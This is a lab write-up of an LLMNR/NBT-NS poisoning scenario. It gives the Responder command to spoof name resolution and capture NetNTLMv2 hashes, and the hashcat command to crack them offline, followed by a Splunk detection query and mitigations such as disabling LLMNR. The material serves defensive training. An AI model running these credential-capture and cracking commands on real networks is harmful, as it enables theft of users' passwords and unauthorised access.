# Scenario 02 — LLMNR / NBT-NS Poisoning

Spoof broadcast name-resolution to capture a **NetNTLMv2** hash, then crack it
offline — the attack that makes a strong password policy matter.

| | |
|---|---|
| **Technique** | LLMNR / NBT-NS poisoning → hash capture → offline cracking |
| **MITRE ATT&CK** | [T1557.001](https://attack.mitre.org/techniques/T1557/001/) — LLMNR/NBT-NS Poisoning and SMB Relay |
| **Attacker** | Kali on the subnet (`eth0`) |
| **Tools** | [`responder`](https://github.com/lgandx/Responder), [`hashcat`](https://hashcat.net/hashcat/) |
| **Key signal** | NetNTLMv2 authentication to a rogue (attacker) host |

## Context

**LLMNR** (Link-Local Multicast Name Resolution) and **NBT-NS** let hosts on the
same subnet resolve names when DNS fails — by *asking every machine on the
network*. That trust is the vulnerability: an attacker who answers these
broadcasts can impersonate the host the victim was looking for.

When a client fails to resolve a name (e.g. a typo'd share `\\fileserver`), it
multicasts an LLMNR query. **Responder** replies *"that's me"* (spoofing), the
victim then tries to authenticate, and the attacker captures the resulting
NetNTLMv2 hash.

## Attack

**1. Identify the interface:**

```bash
ipconfig        # on the victim, to understand the subnet
ip a            # on Kali — here the interface is eth0
```

![Interface / network context](images/ipconfig.png)

**2. Start Responder** to listen and poison:

```bash
sudo responder -I eth0 -dwv
```

When a host on the subnet fails a lookup, Responder answers and captures the
NetNTLMv2 hash:

![Responder capturing a NetNTLMv2 hash](images/responder-capture.png)

The captured hash is saved to [`hash.txt`](hash.txt) (a throwaway lab artifact).

**3. Crack the hash offline** with hashcat (mode `5600` = NetNTLMv2):

```bash
sudo hashcat -m 5600 hash.txt wordlist.txt
```

![hashcat cracking the NetNTLMv2 hash](images/hashcat-crack.png)

> NetNTLMv2 is used whenever a Windows client authenticates to SMB, LDAP, HTTP,
> etc. Capturing it doesn't *break* authentication — but a weak password makes
> the offline crack trivial.

## Detection in Splunk

```spl
index=endpoint EventCode=4624 Logon_Type=3
| stats count by Account_Name, Source_Network_Address
```

Look for authentication to a host that **isn't** a legitimate server — a
workstation suddenly receiving network logons is a red flag. Sysmon network-connection
events (Event ID 3) to the attacker's IP on 139/445 corroborate it.

![Splunk detection of the poisoning activity](images/splunk-detection.png)

## Mitigation

- **Disable LLMNR and NBT-NS** (via GPO: *Turn off multicast name resolution*) so
  hosts rely only on DNS. This is the primary fix.
- **Enforce a strong password policy** (> 14 chars) so any captured hash is
  infeasible to crack — see [`hardening/`](../../hardening/).
- **Require SMB signing** to block the follow-on relay attack
  ([scenario 03](../03-smb-relay/)).
